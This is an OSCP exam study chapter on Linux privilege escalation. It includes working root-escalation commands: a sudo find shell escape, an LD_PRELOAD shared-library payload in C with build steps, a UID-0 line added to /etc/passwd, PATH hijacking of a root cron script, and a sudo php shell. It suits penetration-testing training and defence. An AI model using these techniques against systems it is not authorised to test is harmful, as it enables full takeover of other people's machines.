# Linux Privilege Escalation Techniques

> **Difficulty:** Intermediate  
> **Prerequisites:** [05 - Linux Host Enumeration](05-linux-enumeration.md)  
> **Estimated Study Time:** 3 hours  
> **OSCP Relevance:** Critical (Required for gaining full root compromise on Linux exam machines)

---

## Learning Objectives
- [ ] Master the 7-tier Linux Privilege Escalation Classification Model.
- [ ] Execute privilege escalation via SUID, sudo abuse, capabilities, and cron jobs.
- [ ] Exploit PATH variable manipulation and shared library injection (`LD_PRELOAD`).
- [ ] Verify root access and capture required proof artifacts (`proof.txt`).

---

## 1. What Is It?
Linux privilege escalation is the phase of exploitation where a penetration tester transitions from an initial low-privilege access context (e.g., `www-data`, `nobody`, or an unprivileged local user) to the superuser account: **root (UID 0)**.

## 2. Why Does It Matter?
On the OSCP+ exam, each standalone machine awards 10 points for initial access and 10 points for local privilege escalation. Obtaining low-privilege access alone is insufficient to pass; you must achieve root or SYSTEM to earn full points and retrieve `proof.txt`.

## 3. How Does It Work?
### The 7-Tier Linux Privilege Escalation Model
Every Linux escalation finding fits into one of seven hierarchical tiers:
```text
1. Identity & Group Abuse      (sudo -l, lxd, docker, disk groups)
2. Privilege Delegation        (SUID binaries, Linux capabilities)
3. Scheduled Execution Paths   (cron jobs, systemd timers)
4. Writable Resources          (writable scripts, binaries, /etc/passwd)
5. Environmental & Search Paths (PATH hijacking, LD_PRELOAD, shared libraries)
6. Exposed Credentials         (history, config files, SSH keys, memory)
7. Kernel & Software Exploits  (Dirty COW, PwnKit, Baron Samedit)
```

## 4. Technical Deep Dive
### Verification Decision Tree
Before executing an exploit, validate the path through the decision tree:
```text
Can I influence an execution context?
       │
       ▼
Does that context execute with higher privilege (root)?
       │
       ▼
Can I control code, arguments, configuration, or environment?
       │
       ▼
Can I reproduce the effect safely without crashing the system?
       │
       ▼
Can I prove the resulting root identity (whoami == root)?
```

### High-Frequency Escalation Vectors
1. **Sudo Misconfiguration**:
   - Check `sudo -l`. If a binary like `find`, `vim`, or `awk` is listed, consult GTFOBins:
     ```bash
     sudo find . -exec /bin/sh \; -quit
     ```
   - If `env_keep += LD_PRELOAD` is present:
     ```c
     // shell.c
     #include <stdio.h>
     #include <sys/types.h>
     #include <stdlib.h>
     void _init() {
         unsetenv("LD_PRELOAD");
         setgid(0); setuid(0);
         system("/bin/bash");
     }
     ```
     Compile and run:
     ```bash
     gcc -fPIC -shared -o shell.so shell.c -nostartfiles
     sudo LD_PRELOAD=/tmp/shell.so <allowed_binary>
     ```
2. **SUID Binaries**:
   - Locate unusual SUID files:
     ```bash
     find / -perm -4000 -type f 2>/dev/null
     ```
3. **Writable `/etc/passwd`**:
   - Generate an encrypted password:
     ```bash
     openssl passwd -1 -salt pass123 Password123!
     ```
   - Append to `/etc/passwd`:
     ```text
     hacker:$1$pass123$0bX1k7yH7e1F7v6f.Ww8j0:0:0:root:/root:/bin/bash
     ```
   - Switch user: `su hacker`.
4. **PATH Hijacking in Root Scripts**:
   - If a root cron script executes `backup` without an absolute path:
     ```bash
     echo '/bin/bash' > /tmp/backup
     chmod +x /tmp/backup
     export PATH=/tmp:$PATH
     ```

> ⚠️ This topic requires additional research beyond raw source CS.txt:
> - Shared library hijacking via `LD_LIBRARY_PATH` and RPATH misconfigurations.
> - NFS `no_root_squash` mount exploitation.
> - Detailed kernel exploit triage (Dirty COW, Dirty Pipe, PwnKit).
> *Recommended Sources*: OffSec PEN-200 PrivEsc Module, HackTricks Linux PrivEsc, GTFOBins.

## 5. Enumeration Perspective
Always prioritize configuration weaknesses (sudo, SUID, cron, credentials) over kernel exploits. Kernel exploits risk crashing the target operating system.

## 6. Attack Perspective
Once root is achieved:
```bash
id                  # uid=0(root) gid=0(root)
hostname
ip a
cat /root/proof.txt
```
Capture the required proof screenshot immediately before making any other changes.

## 7. Defensive Perspective
Enforce principle of least privilege. Minimize `sudoers` permissions, mount `/tmp` with `noexec,nosuid`, audit SUID binaries, update kernel patches regularly, and use centralized identity management.

## 8. Real-World Example
On an exam machine, the web user `www-data` had permission to run `sudo /usr/bin/php -a` without a password. Launching interactive PHP:
```bash
sudo php -a
interactive mode enabled

exec("/bin/sh");
```
immediately yielded an interactive root shell.

## 9. Practical Lab Exercise
- **Objective**: Execute privilege escalation via SUID.
- **Procedure**:
  1. On a lab machine, identify an SUID binary using `find / -perm -u=s -type f 2>/dev/null`.
  2. Search for the binary on [GTFOBins](https://gtfobins.github.io/).
  3. Execute the payload and verify root with `id`.
  4. Display `proof.txt` using `cat`.

## 10. Common Mistakes
- Immediately jumping to kernel exploits instead of checking `sudo -l` and cron jobs.
- Forgetting to capture the proof screenshot with `id`, `ip a`, and `proof.txt` visible.

## 11. Related Concepts
- [Linux Filesystem & Permissions](02-files-permissions.md)
- [Linux Users, Groups & Authentication](03-users-groups.md)
- [Linux Privilege Escalation Playbook](../07-privesc/02-linux-privesc.md)
- [Evidence Capture & Proof of Concept](../12-reporting/03-evidence.md)

## 12. OSCP Relevance
### Why does an OSCP student need this?
To earn the 10 privilege escalation points on Linux standalone machines.
### Where does it appear during enumeration?
Following low-privilege shell access.
### How could it become part of an attack path?
Escalating from `www-data` to `root` to complete full system compromise.
### Which later OSCP topic depends on it?
Evidence capture, reporting, and post-exploitation.

## 13. Key Takeaways
- Follow the 7-tier classification model.
- Always check `sudo -l`, SUID binaries, and cron jobs first.
- GTFOBins provides authoritative breakout syntax.

## 14. Knowledge Check
1. What are the 7 tiers of the Linux privilege escalation model?
2. How can `LD_PRELOAD` under `sudo` be abused to escalate to root?

## Sources
- GTFOBins (gtfobins.github.io).
- OffSec PEN-200 Linux Privilege Escalation.
